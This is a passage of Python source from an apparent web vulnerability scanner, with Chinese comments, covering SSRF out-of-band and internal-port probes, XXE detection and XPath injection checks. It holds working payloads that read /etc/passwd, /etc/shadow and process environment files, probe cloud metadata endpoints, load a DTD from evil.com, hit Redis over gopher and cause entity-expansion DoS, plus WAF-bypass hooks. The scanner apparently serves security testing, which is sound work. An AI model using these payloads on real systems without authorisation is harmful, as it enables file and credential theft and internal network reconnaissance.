        for oob_payload, desc in _probe_targets:
            oob_url = oob_payload
            attack_url = build_attack_url(url, param, oob_url, parsed_query)
            try:
                # 禁跟随重定向：目标若把 url/redirect 参数反射进 Location，
                # 扫描器自身跟随 302 会主动请求 OOB 地址，产生"自回调"并误判实锤。
                resp = await async_get(attack_url, session=session, timeout=10, no_retry=True, allow_redirects=False)
                # OOB 不依赖响应回显：只要请求被服务端处理即可
                if isinstance(resp, tuple):
                    oob_records.append((oob_url, resp[0]))
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                logger.debug(f"SSRF OOB 请求失败 {oob_url}: {e}")

        if not oob_records:
            return None

        # 短轮询（复用 verify 阶段的 Interactsh 通道）
        try:
            interactions = await asyncio.wait_for(
                get_interactsh_poll(interactsh_domain, timeout=8,
                                    target=_oob_target), timeout=10
            )
        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug(f"SSRF OOB 轮询失败: {e}")
            interactions = []

        for inter in interactions:
            if not isinstance(inter, dict):
                continue
            raw = str(inter.get("raw-request", ""))
            details = str(inter.get("q-type", "")) + " " + str(inter.get("protocol", ""))
            if scan_id in raw or scan_id in details:
                return {
                    'url': url,
                    'parameter': param,
                    'payload': oob_url,
                    'type': f'SSRF-OOB盲打确认({desc})',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"Interactsh 命中 scan_id={scan_id}（{'DNS' if inter.get('q-type') else 'HTTP'}回调）: "
                        f"{raw[:200]}"
                    ),
                    'diff_ratio': 0.9,
                    'oob_confirmed': True,
                    'method': 'oob_ssrf'
                }

        # 短轮询未命中 → 返回 OOB-pending finding，交由 verify 阶段长轮询按 scan_id 配对确认
        # 只有"请求确实发出成功"的探测才产生 pending（防止不可达参数刷报告）
        if not oob_records:
            return None
        return {
            'url': url,
            'parameter': param,
            'payload': oob_records[0][0],
            'type': 'SSRF-OOB盲打待确认(DNS/HTTP外带)',
            'severity': 'Medium',
            'engine_confidence': '中（待OOB确认）',
            'confidence': 'low',
            'evidence': (
                f"已向参数 {param} 注入 Interactsh 探测域名，等待 DNS/HTTP 回调"
                f"（scan_id={scan_id}）"
            ),
            'diff_ratio': 0.3,
            'oob_pending': True,
            'oob_scan_id': scan_id,
            'oob_domain': interactsh_domain,
            'method': 'oob_ssrf'
        }

    # ============================================================
    # 内网端口扫描（增强版）
    # ============================================================

    async def scan_internal_ports(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        ports: List[int] = None
    ) -> List[Dict]:
        """
        通过 SSRF 扫描内网端口

        参数:
            url: 目标 URL
            param: SSRF 参数名
            parsed_query: 原始查询字符串
            session: aiohttp ClientSession
            ports: 要扫描的端口列表
        """
        if ports is None:
            ports = [22, 80, 443, 3306, 5432, 6379, 27017, 9200, 9092, 2181, 11211]

        findings = []

        for port in ports:
            payload = f"http://127.0.0.1:{port}"
            test_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(test_url, session=session, timeout=5)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                if status < 400 and len(text) > 10:
                    # 检测服务特征
                    service = self._detect_service_by_banner(text, port)
                    findings.append({
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'port': port,
                        'service': service,
                        'type': f'SSRF-内网服务发现({service})',
                        'engine_confidence': '中',
                        'evidence': f"端口 {port} 可访问，服务: {service}",
                        'diff_ratio': 0.5
                    })
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                logger.debug("suppressed exception (engine audit)")

        return findings

    def _detect_service_by_banner(self, text: str, port: int) -> str:
        """根据 Banner 和端口检测服务类型"""
        text_lower = text.lower()

        # 基于端口
        port_service_map = {
            22: 'SSH',
            3306: 'MySQL',
            5432: 'PostgreSQL',
            6379: 'Redis',
            27017: 'MongoDB',
            9200: 'Elasticsearch',
            9092: 'Kafka',
            2181: 'Zookeeper',
            11211: 'Memcached',
            80: 'HTTP',
            443: 'HTTPS',
            8080: 'HTTP-Alt',
        }

        # 基于 Banner
        banner_map = {
            'ssh': 'SSH',
            'mysql': 'MySQL',
            'postgresql': 'PostgreSQL',
            'redis': 'Redis',
            'mongodb': 'MongoDB',
            'elasticsearch': 'Elasticsearch',
            'kafka': 'Kafka',
            'zookeeper': 'Zookeeper',
            'memcached': 'Memcached',
        }

        for banner, service in banner_map.items():
            if banner in text_lower:
                return service

        return port_service_map.get(port, 'Unknown')


class XXEEngine(BaseEngine):
    name = "xxe"
    description = "XXE XML外部实体注入检测引擎"

    priority_params = [
        "xml", "data", "payload", "body", "content",
        "soap", "wsdl", "xsd", "dtd", "entity",
        "document", "request", "message", "envelope"
    ]

    payloads = [
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "Linux passwd"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><root>&xxe;</root>', "Linux hosts"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><root>&xxe;</root>', "Linux shadow"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>', "Windows win.ini"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/system32/drivers/etc/hosts">]><root>&xxe;</root>', "Windows hosts"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]><root>&xxe;</root>', "Linux environ"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://127.0.0.1:80/">]><root>&xxe;</root>', "内网HTTP探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>', "AWS元数据探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://metadata.google.internal/">]><root>&xxe;</root>', "GCP元数据探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><root/>', "参数实体-passwd"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "http://127.0.0.1:80/">%xxe;]><root/>', "参数实体-HTTP"),
        ('<?xml version="1.0"?><!DOCTYPE root SYSTEM "http://evil.com/xxe.dtd"><root>&xxe;</root>', "外部DTD"),
        ('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "UTF-8编码"),
        ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "UTF-16编码"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><root>&xxe;</root>', "PHP Base64编码"),
        ('<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd"/></root>', "XInclude passwd"),
        ('<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://127.0.0.1:80/"/></root>', "XInclude HTTP"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://{{interactsh-domain}}">]><root>&xxe;</root>', "SSRF外带"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a">]><root>&xxe;</root>', "gopher协议-Redis"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa">]><root>&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;</root>', "实体爆炸-DoS"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///nonexistent">]><root>&xxe;</root>', "错误信息探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://127.0.0.1:9999/">]><root>&xxe;</root>', "端口探测"),
    ]

    XXE_INDICATORS = [
        'root:', 'nobody:', 'daemon:', 'bin:', 'sys:',
        'games:', 'man:', 'lp:', 'mail:', 'news:',
        '[boot loader]', '[operating systems]',
        'Windows Registry', 'HKEY_LOCAL_MACHINE',
        '<?php', '<?xml', 'DB_PASSWORD', 'SECRET_KEY',
        'java.io.FileNotFoundException',
        'No such file or directory',
        'Cannot find the declaration of element',
        'Entity not found',
        'XML parsing error',
        'DOCTYPE', 'ENTITY', 'SYSTEM',
        'Connection refused',
        'Connection timed out',
        'Unknown host',
        'ami-id', 'instance-id', 'meta-data',
        'computeMetadata', 'project-id',
        'Redis', 'MySQL', 'PostgreSQL', 'MongoDB',
    ]

    # 安全加固响应的显式拒绝语义（fail-closed：这是"未中招"的证据，不是漏洞特征）。
    # 典型：Java 禁用 DOCTYPE 后返回 "DOCTYPE is disallowed when the feature
    # http://apache.org/xml/features/disallow-doctype-decl set to true"，
    # 其中 "DOCTYPE" 字样命中过泛的 XXE_INDICATORS，曾被误判为 XXE 实锤。
    SAFE_XXE_REJECTION_MARKERS = [
        'disallow-doctype',
        'doctype is disallowed',
        'doctype is not allowed',
        'doctype is forbidden',
        'doctype disabled',
        'external entities are disabled',
        'entity expansion disabled',
        'xxe protection',
    ]

    @classmethod
    def _is_safe_xxe_rejection(cls, text: str) -> bool:
        if not text:
            return False
        t = text.lower()
        return any(m in t for m in cls.SAFE_XXE_REJECTION_MARKERS)

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)
        interactsh_domain = kwargs.get('interactsh_domain', None)

        if not await self._is_xml_target(url, param, normal_text, session):
            self.log_debug(f"目标 {url} 不像是 XML 接口，跳过 XXE 检测")
            return None

        payloads = self.reorder_payloads_by_param(param)

        if interactsh_domain:
            processed_payloads = []
            for payload, desc in payloads:
                if '{{interactsh-domain}}' in payload:
                    new_payload = payload.replace('{{interactsh-domain}}', interactsh_domain)
                    processed_payloads.append((new_payload, f"{desc}(外带)"))
                else:
                    processed_payloads.append((payload, desc))
            payloads = processed_payloads

        if is_static:
            payloads = payloads[:8]

        for payload, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            content_types = [
                'application/xml',
                'text/xml',
                'application/soap+xml',
                'application/x-www-form-urlencoded',
            ]

            for content_type in content_types[:2]:
                try:
                    headers = {'Content-Type': content_type}

                    if '?' in url or param:
                        attack_url = build_attack_url(url, param, payload, parsed_query)
                        resp = await async_get(attack_url, session=session, headers=headers, timeout=settings.timeout)
                    else:
                        # 尝试直接POST XML，同时也尝试JSON包裹的XML
                        resp = await async_post(
                            url,
                            data=payload,
                            headers=headers,
                            session=session,
                            timeout=settings.timeout
                        )
                        # 如果post失败，尝试JSON格式
                        if isinstance(resp, tuple) and resp[0] >= 400:
                            json_payload = {"xml": payload}
                            resp = await async_post(
                                url,
                                json=json_payload,
                                headers={'Content-Type': 'application/json'},
                                session=session,
                                timeout=settings.timeout
                            )

                    if isinstance(resp, tuple):
                        status, text = resp[0], resp[1]
                    else:
                        status, text = resp.status, await resp.text()

                    waf_type = await self.detect_waf(text)
                    if waf_type:
                        self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                        bypass_result = await self.try_waf_bypass(
                            url, param, payload, parsed_query, session,
                            waf_type, normal_resp
                        )
                        if bypass_result:
                            return bypass_result
                        continue

                    if self._has_xxe_indicator(text):
                        # 安全加固响应（显式禁用 DOCTYPE/外部实体）本身含 "DOCTYPE"
                        # 等字样，但恰是"未中招"的证据 —— fail-closed 跳过，防把
                        # 加固响应误判为 XXE 实锤。
                        if self._is_safe_xxe_rejection(text):
                            self.log_debug(
                                "响应为安全拒绝语义（DOCTYPE/外部实体被禁用），跳过 XXE 判定"
                            )
                            continue
                        evidence = self._extract_xxe_evidence(text, payload)
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XXE({desc})',
                            'engine_confidence': '高',
                            'evidence': evidence,
                            'diff_ratio': 0.5
                        }

                    if self._is_base64_content(text):
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XXE-Base64编码({desc})',
                            'engine_confidence': '高',
                            'evidence': f"检测到 Base64 编码内容: {text[:100]}...",
                            'diff_ratio': 0.5,
                            'base64_encoded': True
                        }

                    has_diff, diff_ratio = self.has_response_diff(
                        normal_resp,
                        (status, text, {}),
                        threshold=0.3
                    )
                    if has_diff and len(text) > 100:
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XXE-疑似({desc})',
                            'engine_confidence': '中',
                            'evidence': f"响应长度异常变化 {diff_ratio:.1%}",
                            'diff_ratio': diff_ratio
                        }

                except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                    self.log_debug(f"XXE 检测异常 {param}: {e}")

        return None

    async def _is_xml_target(self, url: str, param: str, normal_text: str, session) -> bool:
        xml_params = ['xml', 'data', 'payload', 'soap', 'wsdl', 'xsd', 'dtd']
        if any(p in param.lower() for p in xml_params):
            return True

        try:
            resp = await async_get(url, session=session, timeout=5)
            if isinstance(resp, tuple):
                headers = resp[2] if len(resp) > 2 else {}
            else:
                headers = resp.headers
            content_type = headers.get('Content-Type', '')
            if 'xml' in content_type.lower() or 'soap' in content_type.lower():
                return True
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")

        if normal_text and ('<?xml' in normal_text or '<soap' in normal_text.lower()):
            return True

        return False

    def _has_xxe_indicator(self, text: str) -> bool:
        text_lower = text.lower()
        for indicator in self.XXE_INDICATORS:
            if indicator.lower() in text_lower:
                return True
        return False

    def _extract_xxe_evidence(self, text: str, payload: str) -> str:
        file_indicators = ['root:', 'nobody:', 'daemon:', 'bin:', 'sys:', 'games:', 'man:', 'lp:', 'mail:', 'news:']
        for indicator in file_indicators:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]

        error_indicators = ['java.io.FileNotFoundException', 'No such file', 'Connection refused']
        for indicator in error_indicators:
            if indicator in text:
                start = max(0, text.find(indicator) - 20)
                end = min(len(text), text.find(indicator) + 100)
                return text[start:end]

        return text[:200]

    def _is_base64_content(self, text: str) -> bool:
        base64_pattern = r'^[A-Za-z0-9+/=]+$'
        lines = text.split('\n')
        base64_lines = 0
        for line in lines:
            line = line.strip()
            if len(line) > 20 and re.match(base64_pattern, line):
                base64_lines += 1
                if base64_lines > 3:
                    return True
        return False

    async def check_xpath_injection(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> Optional[Dict]:
        if not await self._is_xml_target(url, param, normal_resp[1] if isinstance(normal_resp, tuple) else '', session):
            return None

        xpath_payloads = [
            ("' OR '1'='1", "XPath OR注入"),
            ("' OR 1=1 OR '1'='1", "XPath OR注入2"),
            ("' or 'a'='a", "XPath OR注入3"),
            ("']|//*|/*|//*", "XPath Union"),
            ("'] | //* | /*", "XPath Union2"),
            ("' and 1=1 and '1'='1", "XPath AND注入"),
            ("' and 1=2 and '1'='1", "XPath AND注入2"),
            ("' or position()=1", "XPath位置注入"),
            ("' or count(/*)=1", "XPath计数注入"),
            ("' or substring(//user[1]/password,1,1)='a", "XPath布尔盲注"),
        ]

        for payload, desc in xpath_payloads:
            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)
                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                xpath_errors = [
                    'XPath', 'xpath',
                    'Invalid predicate',
                    'Invalid expression',
                    'Axis name',
                    'Invalid token',
                    'Unclosed',
                ]

                for error in xpath_errors:
                    if error.lower() in text.lower():
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XPath注入({desc})',
                            'engine_confidence': '高',
                            'evidence': f"检测到 XPath 错误: {error}",
                            'diff_ratio': 0.5
                        }

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.2
                )
                if has_diff:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'XPath注入-疑似({desc})',
                        'engine_confidence': '中',
                        'evidence': f"响应长度异常变化 {diff_ratio:.1%}",
                        'diff_ratio': diff_ratio
                    }

            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"XPath 检测异常: {e}")

        return None


